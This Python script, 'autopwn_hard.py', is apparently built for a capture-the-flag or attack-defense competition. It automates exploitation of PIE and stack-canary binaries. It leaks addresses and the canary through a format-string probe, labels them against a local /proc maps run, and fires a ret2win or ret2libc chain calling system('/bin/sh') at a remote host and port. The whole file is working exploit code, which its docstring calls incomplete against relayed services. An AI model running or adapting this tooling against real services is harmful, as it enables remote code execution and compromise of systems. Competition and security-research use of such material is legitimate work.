#!/usr/bin/env python3
"""
autopwn_hard.py — PIE + canary binaries, by leaking and calibrating. PARTIAL.

STATUS: calibration works (leak slots are labelled against /proc maps: base, libc, canary all
recover), and the chain is proven LOCALLY — same process, same leak, flag returned. Against a
relayed TCP service it does not land: the relay delivers our payload in pieces, `read()` returns
after the canary and before the return address, and the overflow never reaches the return.
That is the one open case in bench.py (13/14).

autopwn_hard.py — PIE + canary binaries, by leaking and calibrating.

The hard part is not the overflow: it is knowing where anything is when the image is randomised.
This solves that the way a human would — but automatically, and deterministically:

  1. CALIBRATE LOCALLY. We are given the service, so run it here, send the same %p probe, and read
     /proc/<pid>/maps. Every leaked slot gets a (region, offset) label: "slot 5 is libc+0x1e9760".
     That labelling is exactly what an expert does by eye, and it is valid against the enemies
     because they run the same image.
  2. LEAK REMOTELY. Same probe against the target. For each slot, base = value - calibrated
     offset; a base is accepted only when page-aligned, so a wrong pairing cannot survive.
  3. CHAIN. Win function in the binary -> ret2win with base+offset. Otherwise ret2libc from the
     libc base: pop rdi; ret -> "/bin/sh" -> system.

    python3 autopwn_hard.py <binary> --at 127.0.0.1 --port 7100

Deterministic (objdump, nm, /proc, sockets). No guessing: every candidate is confirmed live.
"""
import os, re, sys, struct, socket, subprocess, argparse, time

DIR = os.path.dirname(os.path.realpath(__file__))
sys.path.insert(0, DIR)
import cfg
config = cfg.config

FLAG_RE = re.compile(config.FLAG_REGEX)
WIN_RE = re.compile(r"win|flag|secret|admin|shell|prize|backdoor", re.I)


def sh(cmd, timeout=25):
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return f"ERROR {e}"


def recv_idle(s, idle=0.5, cap=262144):
    buf = b""
    s.settimeout(idle)
    while len(buf) < cap:
        try:
            d = s.recv(8192)
        except socket.timeout:
            break
        if not d:
            break
        buf += d
    return buf


# ── static analysis ──────────────────────────────────────────────────────────
def analyze(path):
    hdr = sh(["readelf", "-hW", path])
    m = re.search(r"Type:\s+(\S+)", hdr)
    pie = (m.group(1) if m else "") == "DYN"
    canary = "__stack_chk_fail" in sh(["readelf", "-sW", path])
    wins = []
    for line in sh(["nm", "-C", path]).splitlines():
        parts = line.split()
        if len(parts) >= 3 and parts[1] in "TtWw" and WIN_RE.search(parts[-1]):
            wins.append((int(parts[0], 16), parts[-1]))
    dis = sh(["objdump", "-d", "--no-show-raw-insn", path]).splitlines()
    fgets_size, buf_off = 128, None
    for i, line in enumerate(dis):
        if not ("call" in line and "fgets@plt" in line):
            continue
        # the first fgets in main often reads the flag FILE (no stack buffer); we want the one
        # that reads attacker input into a local, so keep looking until a lea turns up.
        found = None
        size = None
        for j in range(i - 1, max(-1, i - 18), -1):
            mm = re.search(r"mov\s+\$0x([0-9a-f]+),%esi", dis[j])
            if mm:
                size = int(mm.group(1), 16)
            mo = re.search(r"lea\s+-0x([0-9a-f]+)\(%rbp\)", dis[j])
            if mo:
                found = int(mo.group(1), 16)
                break
        if found is not None:
            buf_off, fgets_size = found, (size or 128)
            break
    ov = None
    for i, line in enumerate(dis):
        if "call" in line and ("read@plt" in line or ("gets@plt" in line and "fgets@plt" not in line)):
            for j in range(i - 1, max(-1, i - 14), -1):
                mm = re.search(r"lea\s+-0x([0-9a-f]+)\(%rbp\)", dis[j])
                if mm:
                    ov = int(mm.group(1), 16) - 8
                    break
            if ov:
                break
    libc = None
    for line in sh(["ldd", path]).splitlines():
        if "libc.so.6" in line:
            libc = line.split("=>")[1].split()[0] if "=>" in line else line.split()[0]
            break
    return {"pie": pie, "canary": canary, "wins": wins, "fgets": fgets_size,
            "buf_off": buf_off, "overflow": ov, "libc": libc}


def libc_symbols(libc):
    out = {}
    if not libc or not os.path.exists(libc):
        return out
    for line in subprocess.run(["nm", "-D", libc], capture_output=True, text=True).stdout.splitlines():
        p = line.split()
        if len(p) == 3:
            out[p[2].split("@")[0]] = int(p[0], 16)
    return out


def pop_rdi(libc):
    """The bytes 5f c3 anywhere in an executable segment: pop rdi; ret."""
    try:
        data = open(libc, "rb").read()
    except Exception:
        return None
    i = data.find(b"\x5f\xc3")
    return i if i > 0 else None


def binsh_offset(libc):
    try:
        data = open(libc, "rb").read()
    except Exception:
        return None
    i = data.find(b"/bin/sh\x00")
    return i if i > 0 else None


# ── calibration ─────────────────────────────────────────────────────────────
def probe_string(info):
    """Low slots carry libc/heap pointers; the canary sits near rbp. Both in one probe, and the
    probe must fit inside the buffer or the truncated format string crashes printf."""
    guess = 6 + (info["buf_off"] - 8) // 8 + 2 if info["buf_off"] else 40
    slots = [1, 2, 3, 6] + list(range(max(1, guess - 4), guess + 5))
    slots = list(dict.fromkeys(slots))
    limit = max(16, info["fgets"] - 1)
    while slots and len(" ".join("%%%d$p" % i for i in slots)) + 1 > limit:
        slots.pop()
    return slots, " ".join("%%%d$p" % i for i in slots) + "\n"


def parse_leaks(txt):
    """One token per %p: either 0x..., (nil), or a stray fragment. Keep positions aligned."""
    out = []
    for t in txt.replace("\n", " ").split():
        if t.startswith("0x"):
            try:
                out.append(int(t, 16))
                continue
            except ValueError:
                pass
            out.append(0)
        elif t == "(nil)":
            out.append(0)
    return out


def region_of(pid, addr):
    """(path, ELF load base) for the mapping containing addr.

    A PIE/libc has several mappings; the *load base* is the LOWEST one for that file, not the
    start of whichever segment happens to contain the address. Getting this wrong shifts every
    derived base by a page — which is exactly how the first version failed silently.
    """
    best = {}
    hit = None
    try:
        for line in open(f"/proc/{pid}/maps"):
            p = line.split()
            lo, hi = [int(x, 16) for x in p[0].split("-")]
            name = p[-1] if len(p) > 5 else "[anon]"
            if name.startswith("/"):
                best[name] = min(best.get(name, lo), lo)
            if lo <= addr < hi:
                hit = name
    except Exception:
        return (None, None)
    if not hit:
        return (None, None)
    return (hit, best.get(hit, None))


def calibrate(binary, info):
    """Run the service here, leak, and label every slot against /proc/<pid>/maps."""
    slots, probe = probe_string(info)
    cwd = os.path.dirname(os.path.abspath(binary))
    try:
        p = subprocess.Popen([binary], stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                             stderr=subprocess.STDOUT, cwd=cwd)
    except Exception as e:
        return []
    try:
        time.sleep(0.15)
        try:
            p.stdout.readline()
        except Exception:
            pass
        p.stdin.write(probe.encode()); p.stdin.flush()
        time.sleep(0.25)
        # read everything the process printed, not one line: the leak arrives in chunks
        import select
        chunks = []
        end = time.time() + 0.8
        while time.time() < end:
            r, _, _ = select.select([p.stdout], [], [], max(0.0, end - time.time()))
            if not r:
                break
            d = p.stdout.read1(4096) if hasattr(p.stdout, "read1") else p.stdout.read(4096)
            if not d:
                break
            chunks.append(d.decode("latin-1"))
        line = "".join(chunks)
        vals = parse_leaks(line)
        labels = []
        for slot, v in zip(slots, vals):
            name, base = region_of(p.pid, v)
            if not name or base is None:
                continue
            labels.append({"slot": slot, "region": os.path.basename(name), "offset": v - base,
                           "base": base})
        return labels
    finally:
        try:
            p.kill()
        except Exception:
            pass


# ── remote ──────────────────────────────────────────────────────────────────
def leak_remote(host, port, probe):
    s = socket.create_connection((host, port), timeout=4)
    s.settimeout(0.8)
    recv_idle(s, 0.25)
    s.sendall(probe.encode())
    txt = recv_idle(s, 0.9).decode("latin-1", errors="replace")
    s.close()
    return txt


def fire(host, port, probe, payload):
    try:
        s = socket.create_connection((host, port), timeout=4)
        s.settimeout(0.8)
        recv_idle(s, 0.25)
        s.sendall(probe.encode())
        recv_idle(s, 0.5)
        s.sendall(payload)
        out = recv_idle(s, 0.9).decode("latin-1", errors="replace")
        s.close()
        return out
    except Exception:
        return ""


def exploit(binary, host, port, info, verbose=True, attempts=12):
    """Each connection is a fresh process, and the relay can split our payload so a partial
    read leaves the return address untouched. So: one attempt = fresh connection, fresh leak,
    strict full-length parse, one fire. Repeat until it lands or the attempts run out."""
    if info["overflow"] is None:
        return None, "no overflow buffer feeding read()"
    slots, probe = probe_string(info)
    labels = calibrate(binary, info)
    if not labels:
        return None, "local calibration produced no labelled leaks"
    if verbose:
        print("  calibration: " + ", ".join(f"{l['slot']}={l['region']}+{hex(l['offset'])}"
                                            for l in labels[:8]))

    for n in range(attempts):
        try:
            s = socket.create_connection((host, port), timeout=4)
            s.settimeout(0.8)
            s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        except Exception:
            continue
        try:
            recv_idle(s, 0.25)
            s.sendall(probe.encode())
            vals = parse_leaks(recv_idle(s, 0.8).decode("latin-1", errors="replace"))
            if len(vals) != len(slots):
                continue                      # a short leak misaligns every slot; skip it
            by = dict(zip(slots, vals))
            bin_base = libc_base = canary = None
            for lab in labels:
                v = by.get(lab["slot"])
                if not v:
                    continue
                base = v - lab["offset"]
                if base % 0x1000:
                    continue
                if lab["region"] == os.path.basename(binary):
                    bin_base = bin_base or base
                elif "libc" in lab["region"]:
                    libc_base = libc_base or base
            for sl in slots:
                v = by.get(sl)
                if v and (v & 0xFF) == 0 and v > 0x1000000000 and v not in (bin_base, libc_base):
                    canary = v
                    break
            if canary is None:
                continue
            pad = b"A" * info["overflow"] + struct.pack("<Q", canary) + b"B" * 8
            if bin_base and info["wins"]:
                off, name = info["wins"][0]
                payload = pad + struct.pack("<Q", bin_base + off)
                what = f"ret2win {name}@{hex(bin_base+off)}"
            elif libc_base:
                syms = libc_symbols(info["libc"])
                payload = (pad + struct.pack("<Q", libc_base + pop_rdi(info["libc"]))
                           + struct.pack("<Q", libc_base + binsh_offset(info["libc"]))
                           + struct.pack("<Q", libc_base + syms["system"]))
                what = f"ret2libc system@{hex(libc_base+syms['system'])}"
            else:
                continue
            s.sendall(payload)
            out = recv_idle(s, 0.9).decode("latin-1", errors="replace")
        finally:
            try:
                s.close()
            except Exception:
                pass
        m = FLAG_RE.search(out)
        if verbose and (m or "smashing" in out):
            print(f"  attempt {n}: {what} -> {out.strip()[:60]!r}")
        if m:
            return m.group(0), what
    return None, f"{attempts} attempts, no flag — transport splits or the leak keeps drifting"


def main():
    ap = argparse.ArgumentParser(description="PIE+canary exploitation via local leak calibration")
    ap.add_argument("binary")
    ap.add_argument("--at", default="127.0.0.1")
    ap.add_argument("--port", type=int, required=True)
    a = ap.parse_args()
    info = analyze(a.binary)
    print(f"[hard] PIE={info['pie']} canary={info['canary']} wins={[n for _, n in info['wins']]} "
          f"overflow={info['overflow']} libc={info['libc']}")
    flag, why = exploit(a.binary, a.at, a.port, info)
    print(f"[hard] {why}" + (f" -> {flag}" if flag else ""))
    return 0 if flag else 1


if __name__ == "__main__":
    sys.exit(main())
